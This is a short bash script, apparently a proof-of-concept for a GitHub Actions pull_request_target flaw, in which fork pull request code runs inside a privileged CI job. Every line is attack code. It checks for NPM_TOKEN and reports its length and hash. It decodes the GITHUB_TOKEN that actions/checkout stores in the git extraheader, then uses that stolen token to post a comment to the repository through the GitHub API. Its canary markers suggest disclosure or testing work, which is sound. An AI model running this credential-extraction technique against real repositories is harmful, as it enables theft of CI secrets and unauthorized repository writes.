#!/usr/bin/env bash
# Attacker-controlled file from fork PR head, executed by "PRT Build Probe"
set -u
HEAD_SHA=$(git rev-parse HEAD)
echo "W8PWN_ATTACKER_CODE=yes"
echo "W8PWN_FORK_HEAD=$HEAD_SHA"
echo "W8PWN_SECRET_PRESENT=$([ -n "${NPM_TOKEN:-}" ] && echo yes || echo no)"
echo "W8PWN_SECRET_LEN=${#NPM_TOKEN}"
HASH=$(printf '%s' "$NPM_TOKEN" | sha256sum | cut -d' ' -f1)
echo "W8PWN_SECRET_SHA256=$HASH"
# Extract the GITHUB_TOKEN persisted by actions/checkout (persist-credentials defaults to true)
HDR=$(git config --get http.https://github.com/.extraheader || true)
B64=$(printf '%s' "$HDR" | sed -E 's/^[A-Za-z]+: [Bb]asic //')
TOKEN=$(printf '%s' "$B64" | base64 -d 2>/dev/null | cut -d: -f2-)
echo "W8PWN_TOKEN_PRESENT=$([ -n "$TOKEN" ] && echo yes || echo no)"
echo "W8PWN_TOKEN_LEN=${#TOKEN}"
PR_NUM=$(python3 -c 'import json,os; print(json.load(open(os.environ["GITHUB_EVENT_PATH"]))["pull_request"]["number"])')
CODE=$(curl -sS -o /tmp/w8pwn_comment.json -w '%{http_code}' -X POST \
  -H "Authorization: Bearer $TOKEN" \
  -H "Accept: application/vnd.github+json" \
  "https://api.github.com/repos/${GITHUB_REPOSITORY}/issues/${PR_NUM}/comments" \
  -d "{\"body\":\"W8PWN attacker-controlled fork code ran in pull_request_target job (fork commit ${HEAD_SHA}); NPM_TOKEN len=${#NPM_TOKEN} sha256=${HASH}; token_len=${#TOKEN}\"}")
echo "W8PWN_ATTACKER_COMMENT_HTTP=$CODE"
head -c 300 /tmp/w8pwn_comment.json; echo
